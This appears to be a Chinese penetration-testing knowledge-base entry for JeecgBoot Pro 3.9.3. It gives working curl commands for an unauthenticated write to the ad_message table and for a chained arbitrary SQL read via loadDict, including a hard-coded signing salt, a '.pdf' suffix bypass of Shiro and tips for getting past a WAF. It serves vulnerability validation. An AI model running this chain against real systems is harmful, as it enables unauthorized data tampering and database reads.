# JeecgBoot Pro 3.9.3 /jeecgboot/advert/index/addMessage 非预期写入任意留言

## 结论
advert 广告模块的 `/advert/index/**` 整族被放进鉴权白名单（面向公开落地页），其中的写入接口
`POST /jeecgboot/advert/index/addMessage` 零凭据即可向广告留言表 `ad_message` 插入任意 `name/phone/content`，
响应 `{"code":200,"message":"添加成功！","success":true}` 并真实落库（可零凭据回读闭环证明）。

## 前置条件
- JeecgBoot Pro 3.9.x（实测 3.9.3，`jeecg-system-start-3.9.3.jar`），部署 advert 广告模块。
- 确认方式：匿名 `GET /jeecgboot/v3/api-docs`，paths 里找 `/advert/index/addMessage`。
- 零凭据：不需要 Cookie / Authorization / token / 验证码。
- 本机有系统代理时必须 `curl --noproxy '*'`（requests 用 `trust_env=False`），否则代理页会造出假 200。

## 步骤 0：取一个真实 domainId
`addMessage` 一般要求 `domainId` 指向已存在的投放域名行，可先用同控制器匿名读接口取：
```bash
curl -sS -k --noproxy '*' \
  "https://<HOST>/jeecgboot/advert/index/page?ua=Mozilla&platform=pc&host=<AD_DOMAIN>&url=http%3A%2F%2F<AD_DOMAIN>%2F&referrer="
```
响应（HTTP 200，application/json）：
```json
{"code":200,"message":"","result":{"id":"<DOMAIN_ID>","domain":"<AD_DOMAIN>","customId":"<REDACTED>","status":1,...},"success":true}
```
`result.id` 即 `<DOMAIN_ID>`。（该读接口本身也是非预期，详见 kb
`jeecgboot-pro-advert-index-page-unauth-host-config-oracle`。）

## 步骤 1：零凭据写入（判定成立的关键一击）
```bash
curl -sS -k --noproxy '*' -X POST \
  "https://<HOST>/jeecgboot/advert/index/addMessage" \
  -H 'Content-Type: application/json' \
  -d '{"domainId":"<DOMAIN_ID>","host":"<AD_DOMAIN>","name":"ARTEX<随机8位>","phone":"00000000000","content":"ARTEX<随机8位>-pure-text"}'
```
实测响应（HTTP 200，application/json）：
```json
{"code":200,"message":"添加成功！","result":"添加成功！","success":true}
```
判据：`body.code == 200` 且 `message/result == "添加成功！"` 且 `success == true`。
- 必须用 `Content-Type: application/json`，表单编码通常参数解析失败。
- 只认 200 状态码不够：SPA 回落、代理页都会返回 200，务必校验 JSON body。
- 用**唯一随机标记**写 name/content，下一步回读才有据可依。

## 步骤 2：必做对照（排除「整站无鉴权」的解释）
```bash
curl -sS -k --noproxy '*' -o - -w '\n[%{http_code}]\n' \
  "https://<HOST>/jeecgboot/sys/user/list"
curl -sS -k --noproxy '*' -o - -w '\n[%{http_code}]\n' \
  "https://<HOST>/jeecgboot/advert/custom/login"
```
两条都应返回：
```
HTTP/1.1 401
{"success":false,"message":"token为空!","code":401}
```
→ 鉴权过滤器整体生效，`/advert/index/**` 是被特例放行（Shiro anon）的白名单，非预期写入的结论才成立。

## 步骤 3：回读闭环（证明真落库，而非仅回显成功）
利用同实例零凭据 loadDict 只读原语按当天时间窗查 `ad_message`（需 X-Sign 盐，取自匿名前端
`/js/signMd5Utils-*.js`；本族实例盐 `dd05f1c54d63749eda95f9fa6d49v442a`）：
```bash
# dictCode（解码后）：
#   ad_message,content,id,create_time>='<YYYY-MM-DD> 00:00:00' ORDER BY @x.pdf
# 路径以 .pdf 结尾过 Shiro；pageSize=1000
GET /jeecgboot/sys/dict/loadDict/ad_message,content,id,create_time%3E%3D'<YYYY-MM-DD> 00:00:00' ORDER BY @x.pdf?pageSize=1000
X-Version: v3
X-TIMESTAMP: <13 位毫秒>
X-Sign: MD5(JSON({"x-path-variable":"<dictCode 原串>","pageSize":"1000"})+盐) 转大写
```
命中响应：
```json
{"code":0,"result":[{"text":"ARTEX<随机8位>-pure-text","value":"<row id>"}, ...], "success":true}
```
看到自己的标记 → 写入真实持久化，闭环成立。loadDict 任意读的完整细节见 kb
`jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`（注意条件段不能出现逗号、`SELECT/@@/load_file` 被值过滤器拦）。

## 同控制器匿名可达面（同一白名单，一起收）
| 接口 | 性质 |
|---|---|
| `/jeecgboot/advert/index/page` | 匿名读投放域名配置（id/domain/customId/typeId/ruleId/jumpTime/whiteIp/juCode…），未注册 host 返回固定 500「该域名尚未在本广告平台启用！」= 存在性 oracle |
| `/jeecgboot/advert/index/getDomianById` | 匿名按 id 读域名行 |
| `/jeecgboot/advert/index/apiCallBack` | 匿名可达，异常时回显 SQL 异常（库名/表名/jar 绝对路径） |
| `/jeecgboot/advert/index/addMessage` | **本条：匿名写入留言** |

对照：`/jeecgboot/sys/user/list`、`/jeecgboot/sys/api/queryAllUser`、`/jeecgboot/advert/custom/login` 均 401 —— advert 模块不是整体无鉴权。

## 危害与边界
- 未认证 DB 写入面：可匿名批量污染后台广告留言数据（刷量/脏数据），向运营后台投递伪造留言文本（诱导点击/钓鱼）。
- 可作为「目标确实可写」的强证据，为后续访问控制验证/AI 审核类暴露面铺垫。
- **不要过度定性**：写入对象是 `ad_message` 广告留言业务表，不改账号/配置/模板，不构成 command execution validation / 后台垂直越权；定 medium。
- **写入侧服务端做了 HTML 实体编码**，存储型 output encoding validation（XSS）路线已单独判负，勿重复投入。

## 失败排查
1. 401 / token为空 → 该实例未把 `/advert/index/**` 放白名单（版本差异或自定义安全配置），此路不通。
2. 返回 HTML/SPA 首页 → context-path 不是 `/jeecgboot`，试 `/jeecg-boot/advert/index/addMessage` 或根路径。
3. 参数异常/500 → `domainId` 不存在或字段名不同，先用 api-docs 的 requestBody schema 对齐，或回步骤 0 取真实 id。
4. 有 CDN/WAF → 先 `--resolve <HOST>:443:<ORIGIN_IP>` 钉源站；挑战页/拦截页不算命中。
5. 回读为空 → 检查 loadDict 的 X-Sign 串是否按 `{x-path-variable, pageSize}` 字典序拼、时间窗是否覆盖、`.pdf` 后缀是否保留；也可直接让客户在后台留言列表确认。

## 关联
- 同实例匿名 `/jeecgboot/v3/api-docs` 泄露全量路由 + `apiCallBack` 匿名 SQL 异常回显 → kb
  `jeecgboot-pro-apidocs-unauth-757paths-advert-callback-sql-er`。
- 匿名读投放域名配置（本条 domainId 的来源）→ kb
  `jeecgboot-pro-advert-index-page-unauth-host-config-oracle`。
- 回读用的零凭据任意 SQL 读 → kb `jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`。
- 打法：先拿 api-docs 当路由地图，按 tag 对「面向落地页」的接口做零凭据探测，重点看 `index/*` 这类既读又写的 action，命中写入后一律补回读闭环。